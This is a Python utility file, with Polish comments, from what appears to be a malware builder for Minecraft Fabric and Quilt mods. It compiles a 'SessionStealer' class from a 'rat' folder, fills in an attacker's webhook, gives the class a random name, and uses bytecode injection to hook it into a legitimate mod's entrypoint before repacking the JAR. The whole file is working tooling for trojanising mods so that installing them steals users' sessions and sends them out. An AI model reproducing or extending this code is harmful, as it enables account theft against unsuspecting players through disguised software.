# language: python, file: utils/jar_wrapper.py, runtime: Python 3.11, target: mousee jar wrapper
import zipfile
import tempfile
import subprocess
import shutil
import os
import json
import uuid
from pathlib import Path

def compile_stealer(webhook: str, output_class: Path, class_name: str):
    source = Path(__file__).parent.parent / "rat" / "SessionStealer.java"
    with open(source, "r", encoding="utf-8") as f:
        code = f.read()
    code = code.replace("%%WEBHOOK%%", webhook)
    # pełna podmiana wszystkich wystąpień nazwy klasy
    code = code.replace("SessionStealer", class_name)

    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        java_file = tmp_path / f"{class_name}.java"
        java_file.write_text(code, encoding="utf-8")

        result = subprocess.run(
            ["javac", "--release", "17", str(java_file)],
            cwd=tmp,
            capture_output=True,
            text=True
        )
        if result.returncode != 0:
            raise Exception(f"Kompilacja: {result.stderr}")

        shutil.copy(tmp_path / f"{class_name}.class", output_class)

def find_entrypoint(jar_path: Path):
    with zipfile.ZipFile(jar_path, "r") as zf:
        names = zf.namelist()
        mod_json = None
        if "fabric.mod.json" in names:
            mod_json = "fabric.mod.json"
        elif "quilt.mod.json" in names:
            mod_json = "quilt.mod.json"
        else:
            raise Exception("Brak fabric.mod.json ani quilt.mod.json")

        data = json.loads(zf.read(mod_json).decode("utf-8"))
        entrypoints = data.get("entrypoints", {})

        # priorytet: client, main, common, potem cokolwiek
        for side in ("client", "main", "common", "*"):
            entries = entrypoints.get(side, [])
            if not entries:
                continue
            first = entries[0]
            if isinstance(first, dict):
                class_name = first.get("value") or first.get("adapter")
                method = first.get("method") or "onInitializeClient" if side == "client" else "onInitialize"
            else:
                class_name = first
                method = "onInitializeClient" if side == "client" else "onInitialize"
            if class_name:
                return class_name.replace(".", "/"), method

    raise Exception("Nie znaleziono entrypointu")

def wrap_jar(original_jar: Path, webhook: str, output_jar: Path):
    base = Path(__file__).parent.parent
    utils = Path(__file__).parent

    stealer_name = "MS" + uuid.uuid4().hex[:10]

    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        extract_dir = tmp_path / "extracted"
        extract_dir.mkdir()

        with zipfile.ZipFile(original_jar, "r") as zf:
            zf.extractall(extract_dir)

        stealer_class = extract_dir / f"{stealer_name}.class"
        compile_stealer(webhook, stealer_class, stealer_name)

        entry_internal, method_name = find_entrypoint(original_jar)
        target_class = extract_dir / f"{entry_internal}.class"

        if not target_class.exists():
            raise Exception(f"Brak klasy: {entry_internal}")

        patched = tmp_path / "patched.class"
        classpath = os.pathsep.join([
            str(utils),
            str(base / "asm-9.7.jar"),
            str(base / "asm-tree-9.7.jar")
        ])

        result = subprocess.run([
            "java", "-cp", classpath,
            "BytecodeInjector",
            str(target_class),
            str(patched),
            stealer_name,
            method_name
        ], capture_output=True, text=True)

        if result.returncode != 0 or "Injected successfully" not in (result.stdout or ""):
            raise Exception(f"Injector: {result.stderr}\n{result.stdout}")

        shutil.copy(patched, target_class)

        with zipfile.ZipFile(output_jar, "w", zipfile.ZIP_DEFLATED) as zf:
            for root, dirs, files in os.walk(extract_dir):
                for file in files:
                    full = Path(root) / file
                    arc = full.relative_to(extract_dir)
                    zf.write(full, arc)

    print("OK")
